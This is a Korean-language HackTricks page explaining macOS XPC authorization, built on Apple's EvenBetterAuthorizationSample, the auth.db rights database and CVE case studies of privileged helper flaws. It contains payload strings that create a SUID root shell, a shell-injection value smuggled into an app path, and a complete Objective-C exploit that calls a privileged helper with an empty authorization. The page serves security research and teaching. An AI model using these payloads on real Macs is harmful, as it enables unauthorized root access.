# <span class="translation-source-anchor" id="macos-xpc-authorization"></span>macOS XPC 인증

{{#include ../../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="xpc-authorization"></span>XPC 인증

Apple은 연결 중인 프로세스에 **공개된 XPC 메서드를 호출할 권한이 있는지** 인증하는 또 다른 방법도 제공합니다.<sup>[[2]](#references)</sup>

애플리케이션이 **권한이 높은 사용자로서 작업을 실행**해야 할 때, 앱 자체를 권한이 높은 사용자로 실행하는 대신 보통 HelperTool을 XPC 서비스로 루트 권한으로 설치합니다. 그러면 앱에서 해당 서비스를 호출해 작업을 수행할 수 있습니다. 하지만 서비스를 호출하는 앱에는 충분한 권한이 있어야 합니다.

### <span class="translation-source-anchor" id="shouldacceptnewconnection-always-yes"></span>ShouldAcceptNewConnection은 항상 YES

예제는 [EvenBetterAuthorizationSample](https://github.com/brenwell/EvenBetterAuthorizationSample)에서 확인할 수 있습니다. `App/AppDelegate.m`에서는 **연결**을 시도해 **HelperTool**에 접속합니다. 그리고 `HelperTool/HelperTool.m`의 함수 **`shouldAcceptNewConnection`** 은 앞서 언급한 요구 사항을 **확인하지 않습니다** . 항상 YES를 반환합니다:<sup>[[1]](#references)</sup>

```objectivec
- (BOOL)listener:(NSXPCListener *)listener shouldAcceptNewConnection:(NSXPCConnection *)newConnection
    // Called by our XPC listener when a new connection comes in.  We configure the connection
    // with our protocol and ourselves as the main object.
{
    assert(listener == self.listener);
    #pragma unused(listener)
    assert(newConnection != nil);

    newConnection.exportedInterface = [NSXPCInterface interfaceWithProtocol:@protocol(HelperToolProtocol)];
    newConnection.exportedObject = self;
    [newConnection resume];

    return YES;
}
```

이 확인을 올바르게 구성하는 방법에 관한 자세한 내용은 다음을 참조하세요:


{{#ref}}
macos-xpc-connecting-process-check/
{{#endref}}

### <span class="translation-source-anchor" id="application-rights"></span>애플리케이션 권한

하지만 HelperTool의 메서드를 호출할 때 **인증 절차가 수행됩니다**.

앱이 시작된 후 `App/AppDelegate.m`의 함수 **`applicationDidFinishLaunching`** 은 비어 있는 권한 참조를 생성합니다. 이는 항상 성공해야 합니다.\
그런 다음 `setupAuthorizationRights`를 호출해 해당 권한 참조에 **몇 가지 권한을 추가**하려고 합니다:

```objectivec
- (void)applicationDidFinishLaunching:(NSNotification *)note
{
    [...]
    err = AuthorizationCreate(NULL, NULL, 0, &self->_authRef);
    if (err == errAuthorizationSuccess) {
        err = AuthorizationMakeExternalForm(self->_authRef, &extForm);
    }
    if (err == errAuthorizationSuccess) {
        self.authorization = [[NSData alloc] initWithBytes:&extForm length:sizeof(extForm)];
    }
    assert(err == errAuthorizationSuccess);

    // If we successfully connected to Authorization Services, add definitions for our default
    // rights (unless they're already in the database).

    if (self->_authRef) {
        [Common setupAuthorizationRights:self->_authRef];
    }

    [self.window makeKeyAndOrderFront:self];
}
```

`Common/Common.m`의 함수 `setupAuthorizationRights`는 애플리케이션의 권한을 인증 데이터베이스 `/var/db/auth.db`에 저장합니다. 데이터베이스에 아직 없는 권한만 추가한다는 점에 유의하세요:

```objectivec
+ (void)setupAuthorizationRights:(AuthorizationRef)authRef
    // See comment in header.
{
    assert(authRef != NULL);
    [Common enumerateRightsUsingBlock:^(NSString * authRightName, id authRightDefault, NSString * authRightDesc) {
        OSStatus    blockErr;

        // First get the right.  If we get back errAuthorizationDenied that means there's
        // no current definition, so we add our default one.

        blockErr = AuthorizationRightGet([authRightName UTF8String], NULL);
        if (blockErr == errAuthorizationDenied) {
            blockErr = AuthorizationRightSet(
                authRef,                                    // authRef
                [authRightName UTF8String],                 // rightName
                (__bridge CFTypeRef) authRightDefault,      // rightDefinition
                (__bridge CFStringRef) authRightDesc,       // descriptionKey
                NULL,                                       // bundle (NULL implies main bundle)
                CFSTR("Common")                             // localeTableName
            );
            assert(blockErr == errAuthorizationSuccess);
        } else {
            // A right already exists (err == noErr) or any other error occurs, we
            // assume that it has been set up in advance by the system administrator or
            // this is the second time we've run.  Either way, there's nothing more for
            // us to do.
        }
    }];
}
```

애플리케이션 권한을 가져오는 데 사용되는 함수는 `enumerateRightsUsingBlock`이며, 해당 권한은 `commandInfo`에 정의되어 있습니다:

```objectivec
static NSString * kCommandKeyAuthRightName    = @"authRightName";
static NSString * kCommandKeyAuthRightDefault = @"authRightDefault";
static NSString * kCommandKeyAuthRightDesc    = @"authRightDescription";

+ (NSDictionary *)commandInfo
{
    static dispatch_once_t sOnceToken;
    static NSDictionary *  sCommandInfo;

    dispatch_once(&sOnceToken, ^{
        sCommandInfo = @{
            NSStringFromSelector(@selector(readLicenseKeyAuthorization:withReply:)) : @{
                kCommandKeyAuthRightName    : @"com.example.apple-samplecode.EBAS.readLicenseKey",
                kCommandKeyAuthRightDefault : @kAuthorizationRuleClassAllow,
                kCommandKeyAuthRightDesc    : NSLocalizedString(
                    @"EBAS is trying to read its license key.",
                    @"prompt shown when user is required to authorize to read the license key"
                )
            },
            NSStringFromSelector(@selector(writeLicenseKey:authorization:withReply:)) : @{
                kCommandKeyAuthRightName    : @"com.example.apple-samplecode.EBAS.writeLicenseKey",
                kCommandKeyAuthRightDefault : @kAuthorizationRuleAuthenticateAsAdmin,
                kCommandKeyAuthRightDesc    : NSLocalizedString(
                    @"EBAS is trying to write its license key.",
                    @"prompt shown when user is required to authorize to write the license key"
                )
            },
            NSStringFromSelector(@selector(bindToLowNumberPortAuthorization:withReply:)) : @{
                kCommandKeyAuthRightName    : @"com.example.apple-samplecode.EBAS.startWebService",
                kCommandKeyAuthRightDefault : @kAuthorizationRuleClassAllow,
                kCommandKeyAuthRightDesc    : NSLocalizedString(
                    @"EBAS is trying to start its web service.",
                    @"prompt shown when user is required to authorize to start the web service"
                )
            }
        };
    });
    return sCommandInfo;
}

+ (NSString *)authorizationRightForCommand:(SEL)command
    // See comment in header.
{
    return [self commandInfo][NSStringFromSelector(command)][kCommandKeyAuthRightName];
}

+ (void)enumerateRightsUsingBlock:(void (^)(NSString * authRightName, id authRightDefault, NSString * authRightDesc))block
    // Calls the supplied block with information about each known authorization right..
{
    [self.commandInfo enumerateKeysAndObjectsUsingBlock:^(id key, id obj, BOOL *stop) {
        #pragma unused(key)
        #pragma unused(stop)
        NSDictionary *  commandDict;
        NSString *      authRightName;
        id              authRightDefault;
        NSString *      authRightDesc;

        // If any of the following asserts fire it's likely that you've got a bug
        // in sCommandInfo.

        commandDict = (NSDictionary *) obj;
        assert([commandDict isKindOfClass:[NSDictionary class]]);

        authRightName = [commandDict objectForKey:kCommandKeyAuthRightName];
        assert([authRightName isKindOfClass:[NSString class]]);

        authRightDefault = [commandDict objectForKey:kCommandKeyAuthRightDefault];
        assert(authRightDefault != nil);

        authRightDesc = [commandDict objectForKey:kCommandKeyAuthRightDesc];
        assert([authRightDesc isKindOfClass:[NSString class]]);

        block(authRightName, authRightDefault, authRightDesc);
    }];
}
```

즉, 이 과정이 끝나면 `commandInfo`에 선언된 권한이 `/var/db/auth.db`에 저장됩니다. **인증이 필요한** **각 메서드**에 대해 데이터베이스에는 **권한 이름**과 **`kCommandKeyAuthRightDefault`** 이 포함됩니다. 후자는 **누가 이 권한을 얻을 수 있는지 나타냅니다**.<sup>[[1]](#references)</sup>

권한에 접근할 수 있는 대상을 나타내는 범위에는 여러 종류가 있습니다. 그중 일부는 [AuthorizationDB.h](https://github.com/aosm/Security/blob/master/Security/libsecurity_authorization/lib/AuthorizationDB.h)에 정의되어 있고([여기에서 전체 목록을 확인할 수 있습니다](https://www.dssw.co.uk/reference/authorization-rights/)), 요약하면 다음과 같습니다:<sup>[[9]](#references)[[10]](#references)</sup>

<table><thead><tr><th width="284.3333333333333">Name</th><th width="165">Value</th><th>Description</th></tr></thead><tbody><tr><td><code>kAuthorizationRuleClassAllow</code></td><td><code>allow</code></td><td>Anyone</td></tr><tr><td><code>kAuthorizationRuleClassDeny</code></td><td><code>deny</code></td><td>Nobody</td></tr><tr><td><code>kAuthorizationRuleIsAdmin</code></td><td><code>is-admin</code></td><td>Current user needs to be an admin (inside admin group)</td></tr><tr><td><code>kAuthorizationRuleAuthenticateAsSessionUser</code></td><td><code>authenticate-session-owner</code></td><td>Ask user to authenticate.</td></tr><tr><td><code>kAuthorizationRuleAuthenticateAsAdmin</code></td><td><code>authenticate-admin</code></td><td>Ask user to authenticate. He needs to be an admin (inside admin group)</td></tr><tr><td><code>kAuthorizationRightRule</code></td><td><code>rule</code></td><td>Specify rules</td></tr><tr><td><code>kAuthorizationComment</code></td><td><code>comment</code></td><td>Specify some extra comments on the right</td></tr></tbody></table>

### <span class="translation-source-anchor" id="rights-verification"></span>권한 확인

`HelperTool/HelperTool.m`의 함수 **`readLicenseKeyAuthorization`** 는 **`checkAuthorization`** 함수를 호출해 호출자가 해당 메서드를 **실행할 권한이 있는지** 확인합니다. 이 함수는 호출 프로세스가 보낸 **authData**의 **형식이 올바른지** 확인한 다음, 특정 메서드를 호출할 **권한을 얻으려면 무엇이 필요한지** 확인합니다. 모든 것이 잘 되면 **반환된 `error`는 `nil`** 입니다:

```objectivec
- (NSError *)checkAuthorization:(NSData *)authData command:(SEL)command
{
    [...]

    // First check that authData looks reasonable.

    error = nil;
    if ( (authData == nil) || ([authData length] != sizeof(AuthorizationExternalForm)) ) {
        error = [NSError errorWithDomain:NSOSStatusErrorDomain code:paramErr userInfo:nil];
    }

    // Create an authorization ref from that the external form data contained within.

    if (error == nil) {
        err = AuthorizationCreateFromExternalForm([authData bytes], &authRef);

        // Authorize the right associated with the command.

        if (err == errAuthorizationSuccess) {
            AuthorizationItem   oneRight = { NULL, 0, NULL, 0 };
            AuthorizationRights rights   = { 1, &oneRight };

            oneRight.name = [[Common authorizationRightForCommand:command] UTF8String];
            assert(oneRight.name != NULL);

            err = AuthorizationCopyRights(
                authRef,
                &rights,
                NULL,
                kAuthorizationFlagExtendRights | kAuthorizationFlagInteractionAllowed,
                NULL
            );
        }
        if (err != errAuthorizationSuccess) {
            error = [NSError errorWithDomain:NSOSStatusErrorDomain code:err userInfo:nil];
        }
    }

    if (authRef != NULL) {
        junk = AuthorizationFree(authRef, 0);
        assert(junk == errAuthorizationSuccess);
    }

    return error;
}
```

해당 메서드를 호출할 **권한을 얻기 위한 요구 사항을 확인하기 위해** , `authorizationRightForCommand`는 앞서 언급한 **`commandInfo`** 객체를 확인합니다. 그런 다음 **`AuthorizationCopyRights`** 를 호출하여 **호출자에게 함수를 실행할 권한이 있는지** 확인합니다(플래그를 통해 사용자와 상호 작용할 수 있다는 점에 유의하세요).<sup>[[1]](#references)[[3]](#references)</sup>

이 경우 `readLicenseKeyAuthorization` 함수를 호출하기 위해 `kCommandKeyAuthRightDefault`는 `@kAuthorizationRuleClassAllow`로 정의되어 있습니다. 따라서 **누구나 이 함수를 호출할 수 있습니다**.

### <span class="translation-source-anchor" id="db-information"></span>DB 정보

이 정보는 `/var/db/auth.db`에 저장된다고 언급했습니다. 저장된 모든 규칙은 다음 명령어로 나열할 수 있습니다:

```sql
sudo sqlite3 /var/db/auth.db
SELECT name FROM rules;
SELECT name FROM rules WHERE name LIKE '%safari%';
```

그런 다음 다음 명령어로 누가 해당 권한에 접근할 수 있는지 확인할 수 있습니다:

```bash
security authorizationdb read com.apple.safaridriver.allow
```

### <span class="translation-source-anchor" id="permissive-rights"></span>허용적인 권한

**모든 권한 설정**은 [**여기에서**](https://www.dssw.co.uk/reference/authorization-rights/) 확인할 수 있습니다. 사용자 상호 작용이 필요하지 않은 조합은 다음과 같습니다:<sup>[[10]](#references)</sup>

1. **'사용자 인증': 'false'**
   - 이것은 가장 직접적인 키입니다. `false`로 설정하면 사용자가 이 권한을 얻기 위해 인증 정보를 제공할 필요가 없음을 나타냅니다.
   - 이는 **아래 두 항목 중 하나와 조합하거나 사용자가 속해야 하는 그룹을 지정할 때** 사용됩니다.
2. **'루트 허용': 'true'**
   - 사용자가 루트 사용자(상승된 권한을 가진 계정)로 작동 중이고 이 키가 `true`로 설정되어 있다면, 루트 사용자는 추가 인증 없이 이 권한을 얻을 수 있습니다. 하지만 일반적으로 루트 사용자 상태가 되려면 이미 인증이 필요하므로, 대부분의 사용자에게 이는 "인증 불필요" 상황이 아닙니다.
3. **'세션 소유자': 'true'**
   - `true`로 설정하면 세션 소유자(현재 로그인한 사용자)가 이 권한을 자동으로 얻게 됩니다. 사용자가 이미 로그인되어 있다면 추가 인증을 건너뛸 수 있습니다.
4. **'shared': 'true'**
   - 이 키는 인증 없이 권한을 부여하지 않습니다. 대신 `true`로 설정하면 해당 권한이 인증된 후 여러 프로세스가 각자 다시 인증하지 않고 공유할 수 있다는 의미입니다. 그러나 `'authenticate-user': 'false'`와 같은 다른 키와 조합하지 않는 한, 권한을 처음 부여할 때는 여전히 인증이 필요합니다.

[**이 스크립트**](https://gist.github.com/carlospolop/96ecb9e385a4667b9e40b24e878652f9)를 사용하여 주요 권한을 확인할 수 있습니다:

```bash
Rights with 'authenticate-user': 'false':
is-admin (admin), is-admin-nonshared (admin), is-appstore (_appstore), is-developer (_developer), is-lpadmin (_lpadmin), is-root (run as root), is-session-owner (session owner), is-webdeveloper (_webdeveloper), system-identity-write-self (session owner), system-install-iap-software (run as root), system-install-software-iap (run as root)

Rights with 'allow-root': 'true':
com-apple-aosnotification-findmymac-remove, com-apple-diskmanagement-reservekek, com-apple-openscripting-additions-send, com-apple-reportpanic-fixright, com-apple-servicemanagement-blesshelper, com-apple-xtype-fontmover-install, com-apple-xtype-fontmover-remove, com-apple-dt-instruments-process-analysis, com-apple-dt-instruments-process-kill, com-apple-pcastagentconfigd-wildcard, com-apple-trust-settings-admin, com-apple-wifivelocity, com-apple-wireless-diagnostics, is-root, system-install-iap-software, system-install-software, system-install-software-iap, system-preferences, system-preferences-accounts, system-preferences-datetime, system-preferences-energysaver, system-preferences-network, system-preferences-printing, system-preferences-security, system-preferences-sharing, system-preferences-softwareupdate, system-preferences-startupdisk, system-preferences-timemachine, system-print-operator, system-privilege-admin, system-services-networkextension-filtering, system-services-networkextension-vpn, system-services-systemconfiguration-network, system-sharepoints-wildcard

Rights with 'session-owner': 'true':
authenticate-session-owner, authenticate-session-owner-or-admin, authenticate-session-user, com-apple-safari-allow-apple-events-to-run-javascript, com-apple-safari-allow-javascript-in-smart-search-field, com-apple-safari-allow-unsigned-app-extensions, com-apple-safari-install-ephemeral-extensions, com-apple-safari-show-credit-card-numbers, com-apple-safari-show-passwords, com-apple-icloud-passwordreset, com-apple-icloud-passwordreset, is-session-owner, system-identity-write-self, use-login-window-ui
```

### <span class="translation-source-anchor" id="authorization-bypass-case-studies"></span>권한 우회 사례 분석

- **CVE-2025-65842 – Acustica Audio Aquarius HelperTool**: 권한이 상승된 Mach 서비스 `com.acustica.HelperTool`는 모든 연결을 허용하며, 해당 서비스의 `checkAuthorization:` 루틴은 `AuthorizationCopyRights(NULL, …)`를 호출합니다. 따라서 32바이트 블롭은 무엇이든 통과합니다. 이어서 `executeCommand:authorization:withReply:`는 공격자가 제어하는 쉼표로 구분된 문자열을 루트 권한으로 `NSTask`에 전달하므로, 다음과 같은 페이로드를 만들 수 있습니다:

```bash
"/bin/sh,-c,cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash"
```

손쉽게 SUID root 셸을 만들 수 있습니다. 자세한 내용은 [이 글](https://almightysec.com/helpertool-xpc-service-local-privilege-escalation/)을 참조하세요.<sup>[[6]](#references)</sup>
- **CVE-2025-55076 – Plugin Alliance InstallationHelper**: 리스너는 항상 YES를 반환하며, 동일한 NULL `AuthorizationCopyRights` 패턴이 `checkAuthorization:`에 나타납니다. 메서드 `exchangeAppWithReply:`는 공격자 입력을 `system()` 문자열에 두 번 이어 붙입니다. 따라서 `appPath`에 셸 메타 문자를 삽입하면(예: `"/Applications/Test.app";chmod 4755 /tmp/rootbash;`) Mach 서비스 `com.plugin-alliance.pa-installationhelper`를 통해 root 권한으로 코드를 실행할 수 있습니다. 자세한 내용은 [여기](https://almightysec.com/Plugin-Alliance-HelperTool-XPC-Service-Local-Privilege-Escalation/)를 참조하세요.<sup>[[7]](#references)</sup>
- **CVE-2024-4395 – Jamf Compliance Editor helper**: 감사를 실행하면 `/Library/LaunchDaemons/com.jamf.complianceeditor.helper.plist`Mach 서비스 `com.jamf.complianceeditor.helper`가 노출되며, `-executeScriptAt:arguments:then:`을 내보내면서 호출자의 `AuthorizationExternalForm`이나 코드 서명을 검증하지 않습니다. 간단한 익스플로잇은 빈 참조를 `AuthorizationCreate`로 만들고, `[[NSXPCConnection alloc] initWithMachServiceName:options:NSXPCConnectionPrivileged]`연결한 다음 해당 메서드를 호출해 임의의 바이너리를 root 권한으로 실행합니다. 전체 리버싱 노트와 PoC는 [Mykola Grymalyuk의 글](https://khronokernel.com/macos/2024/05/01/CVE-2024-4395.html)에서 확인할 수 있습니다.<sup>[[4]](#references)</sup>
- **CVE-2025-25251 – FortiClient Mac helper**: FortiClient Mac 7.0.0–7.0.14, 7.2.0–7.2.8 및 7.4.0–7.4.2는 권한 검사 장치가 없는 특권 헬퍼에 도달하는 조작된 XPC 메시지를 허용했습니다. 헬퍼가 자체 특권 `AuthorizationRef`를 신뢰했기 때문에, 서비스에 메시지를 보낼 수 있는 로컬 사용자는 누구나 헬퍼를 속여 임의의 구성 변경이나 명령을 root 권한으로 실행하게 할 수 있었습니다. 자세한 내용은 [SentinelOne의 권고 요약](https://www.sentinelone.com/vulnerability-database/cve-2025-25251/)을 참조하세요.<sup>[[5]](#references)</sup>

#### <span class="translation-source-anchor" id="rapid-triage-tips"></span>신속한 초기 분석 팁

- 앱에 GUI와 헬퍼가 모두 포함되어 있다면 두 구성 요소의 코드 요구 사항을 비교하고, `shouldAcceptNewConnection`이 `-setCodeSigningRequirement:` (또는 `SecCodeCopySigningInformation` 검증)을 사용해 리스너를 제한하는지 확인하세요. 검사가 누락되면 Jamf 사례와 같은 CWE-863 상황이 발생하는 경우가 많습니다. 간단히 살펴보면 다음과 같습니다.

```bash
codesign --display --requirements - /Applications/Jamf\ Compliance\ Editor.app
```

- 헬퍼가 권한을 부여한다고 *생각하는* 대상과 클라이언트가 실제로 제공하는 대상을 비교하세요. 리버싱할 때는 `AuthorizationCopyRights`에서 중단점을 설정하고 `AuthorizationRef`가 헬퍼 자체의 특권 컨텍스트가 아니라 (클라이언트가 제공한) `AuthorizationCreateFromExternalForm`에서 비롯되는지 확인하세요. 그렇지 않다면 위 사례와 유사한 CWE-863 패턴을 발견했을 가능성이 높습니다.

## <span class="translation-source-anchor" id="reversing-authorization"></span>Authorization 리버싱

### <span class="translation-source-anchor" id="checking-if-evenbetterauthorization-is-used"></span>EvenBetterAuthorization 사용 여부 확인

다음 함수를 찾았다면: **`[HelperTool checkAuthorization:command:]`** 프로세스가 앞서 언급한 권한 부여 스키마를 사용하고 있을 가능성이 큽니다.

<figure><img src="../../../../../images/image (42).png" alt=""><figcaption></figcaption></figure>

이 함수가 `AuthorizationCreateFromExternalForm`, `authorizationRightForCommand`, `AuthorizationCopyRights`, `AuthorizationFree` 등의 API를 호출한다면, [**EvenBetterAuthorizationSample**](https://github.com/brenwell/EvenBetterAuthorizationSample/blob/e1052a1855d3a5e56db71df5f04e790bfd4389c4/HelperTool/HelperTool.m#L101-L154) 패턴을 사용하고 있는 것입니다.

**`/var/db/auth.db`** 를 확인해 사용자 상호작용 없이 일부 특권 작업을 호출할 권한을 얻을 수 있는지 살펴보세요.

### <span class="translation-source-anchor" id="protocol-communication"></span>프로토콜 통신

그런 다음 XPC 서비스와 통신을 설정할 수 있도록 프로토콜 스키마를 찾아야 합니다.

함수 **`shouldAcceptNewConnection`** 은 내보내는 프로토콜을 나타냅니다:

<figure><img src="../../../../../images/image (44).png" alt=""><figcaption></figcaption></figure>

이 경우 EvenBetterAuthorizationSample과 동일합니다. [**이 줄을 확인하세요**](https://github.com/brenwell/EvenBetterAuthorizationSample/blob/e1052a1855d3a5e56db71df5f04e790bfd4389c4/HelperTool/HelperTool.m#L94).

사용 중인 프로토콜의 이름을 알면 다음을 사용해 **헤더 정의를 덤프**할 수 있습니다:

```bash
class-dump /Library/PrivilegedHelperTools/com.example.HelperTool

[...]
@protocol HelperToolProtocol
- (void)overrideProxySystemWithAuthorization:(NSData *)arg1 setting:(NSDictionary *)arg2 reply:(void (^)(NSError *))arg3;
- (void)revertProxySystemWithAuthorization:(NSData *)arg1 restore:(BOOL)arg2 reply:(void (^)(NSError *))arg3;
- (void)legacySetProxySystemPreferencesWithAuthorization:(NSData *)arg1 enabled:(BOOL)arg2 host:(NSString *)arg3 port:(NSString *)arg4 reply:(void (^)(NSError *, BOOL))arg5;
- (void)getVersionWithReply:(void (^)(NSString *))arg1;
- (void)connectWithEndpointReply:(void (^)(NSXPCListenerEndpoint *))arg1;
@end
[...]
```

마지막으로, 이 서비스와 통신하려면 **노출된 Mach 서비스의 이름**만 알면 됩니다. 이를 알아내는 방법은 여러 가지입니다:

- 사용 중인 Mach 서비스를 확인할 수 있는 **`[HelperTool init]`** 에서:

<figure><img src="../../../../../images/image (41).png" alt=""><figcaption></figcaption></figure>

- launchd plist에서:

```xml
cat /Library/LaunchDaemons/com.example.HelperTool.plist

[...]

	<key>MachServices</key>
	<dict>
		<key>com.example.HelperTool</key>
		<true/>
	</dict>
[...]
```

### <span class="translation-source-anchor" id="exploit-example"></span>익스플로잇 예시

이 예시에서는 다음을 생성합니다:

- 함수들이 포함된 프로토콜 정의
- 액세스를 요청하는 데 사용할 빈 인증 객체
- XPC 서비스에 대한 연결
- 연결에 성공하면 함수를 호출

```objectivec
// gcc -framework Foundation -framework Security expl.m -o expl

#import <Foundation/Foundation.h>
#import <Security/Security.h>

// Define a unique service name for the XPC helper
static NSString* XPCServiceName = @"com.example.XPCHelper";

// Define the protocol for the helper tool
@protocol XPCHelperProtocol
- (void)applyProxyConfigWithAuthorization:(NSData *)authData settings:(NSDictionary *)settings reply:(void (^)(NSError *))callback;
- (void)resetProxyConfigWithAuthorization:(NSData *)authData restoreDefault:(BOOL)shouldRestore reply:(void (^)(NSError *))callback;
- (void)legacyConfigureProxyWithAuthorization:(NSData *)authData enabled:(BOOL)isEnabled host:(NSString *)hostAddress port:(NSString *)portNumber reply:(void (^)(NSError *, BOOL))callback;
- (void)fetchVersionWithReply:(void (^)(NSString *))callback;
- (void)establishConnectionWithReply:(void (^)(NSXPCListenerEndpoint *))callback;
@end

int main(void) {
    NSData *authData;
    OSStatus status;
    AuthorizationExternalForm authForm;
    AuthorizationRef authReference = {0};
    NSString *proxyAddress = @"127.0.0.1";
    NSString *proxyPort = @"4444";
    Boolean isProxyEnabled = true;

    // Create an empty authorization reference
    status = AuthorizationCreate(NULL, kAuthorizationEmptyEnvironment, kAuthorizationFlagDefaults, &authReference);
    const char* errorMsg = CFStringGetCStringPtr(SecCopyErrorMessageString(status, nil), kCFStringEncodingMacRoman);
    NSLog(@"OSStatus: %s", errorMsg);

    // Convert the authorization reference to an external form
    if (status == errAuthorizationSuccess) {
        status = AuthorizationMakeExternalForm(authReference, &authForm);
        errorMsg = CFStringGetCStringPtr(SecCopyErrorMessageString(status, nil), kCFStringEncodingMacRoman);
        NSLog(@"OSStatus: %s", errorMsg);
    }

    // Convert the external form to NSData for transmission
    if (status == errAuthorizationSuccess) {
        authData = [[NSData alloc] initWithBytes:&authForm length:sizeof(authForm)];
        errorMsg = CFStringGetCStringPtr(SecCopyErrorMessageString(status, nil), kCFStringEncodingMacRoman);
        NSLog(@"OSStatus: %s", errorMsg);
    }

    // Ensure the authorization was successful
    assert(status == errAuthorizationSuccess);

    // Establish an XPC connection
    NSString *serviceName = XPCServiceName;
    NSXPCConnection *xpcConnection = [[NSXPCConnection alloc] initWithMachServiceName:serviceName options:0x1000];
    NSXPCInterface *xpcInterface = [NSXPCInterface interfaceWithProtocol:@protocol(XPCHelperProtocol)];
    [xpcConnection setRemoteObjectInterface:xpcInterface];
    [xpcConnection resume];

    // Handle errors for the XPC connection
    id remoteProxy = [xpcConnection remoteObjectProxyWithErrorHandler:^(NSError *error) {
        NSLog(@"[-] Connection error");
        NSLog(@"[-] Error: %@", error);
    }];

    // Log the remote proxy and connection objects
    NSLog(@"Remote Proxy: %@", remoteProxy);
    NSLog(@"XPC Connection: %@", xpcConnection);

    // Use the legacy method to configure the proxy
    [remoteProxy legacyConfigureProxyWithAuthorization:authData enabled:isProxyEnabled host:proxyAddress port:proxyPort reply:^(NSError *error, BOOL success) {
        NSLog(@"Response: %@", error);
    }];

    // Allow some time for the operation to complete
    [NSThread sleepForTimeInterval:10.0f];

    NSLog(@"Finished!");
}
```

## <span class="translation-source-anchor" id="other-xpc-privilege-helpers-abused"></span>악용된 기타 XPC 권한 헬퍼

- [https://blog.securelayer7.net/applied-endpointsecurity-framework-previlege-escalation/?utm_source=pocket_shared](https://blog.securelayer7.net/applied-endpointsecurity-framework-previlege-escalation/?utm_source=pocket_shared)<sup>[[8]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Apple 개발자 — EvenBetterAuthorizationSample](https://developer.apple.com/library/archive/samplecode/EvenBetterAuthorizationSample/Introduction/Intro.html) ([GitHub 미러](https://github.com/brenwell/EvenBetterAuthorizationSample))
- [2] [Apple 개발자 — Authorization Services](https://developer.apple.com/documentation/security/authorization-services)
- [3] [Apple 개발자 — `AuthorizationCopyRights`](https://developer.apple.com/documentation/security/authorizationcopyrights(_:_:_:_:_:))
- [4] [CVE-2024-4395: Jamf Compliance Editor 권한 상승](https://khronokernel.com/macos/2024/05/01/CVE-2024-4395.html)
- [5] [CVE-2025-25251: FortiClient Mac 권한 상승 취약점](https://www.sentinelone.com/vulnerability-database/cve-2025-25251/)
- [6] [CVE-2025-65842 – macOS의 Aquarius Desktop에서 발생하는 Acustica Audio HelperTool XPC 서비스 로컬 권한 상승](https://almightysec.com/helpertool-xpc-service-local-privilege-escalation/)
- [7] [CVE-2025-55076 – Plugin Alliance InstallationHelper XPC 서비스 로컬 권한 상승](https://almightysec.com/Plugin-Alliance-HelperTool-XPC-Service-Local-Privilege-Escalation/)
- [8] [CVE-2019-8805: Apple EndpointSecurity 프레임워크 권한 상승 (SecureLayer7)](https://blog.securelayer7.net/applied-endpointsecurity-framework-previlege-escalation/?utm_source=pocket_shared)
- [9] [Apple 오픈 소스 — AuthorizationDB.h](https://github.com/aosm/Security/blob/master/Security/libsecurity_authorization/lib/AuthorizationDB.h)
- [10] [권한 항목 참조 (dssw.co.uk)](https://www.dssw.co.uk/reference/authorization-rights/)

{{#include ../../../../../banners/hacktricks-training.md}}
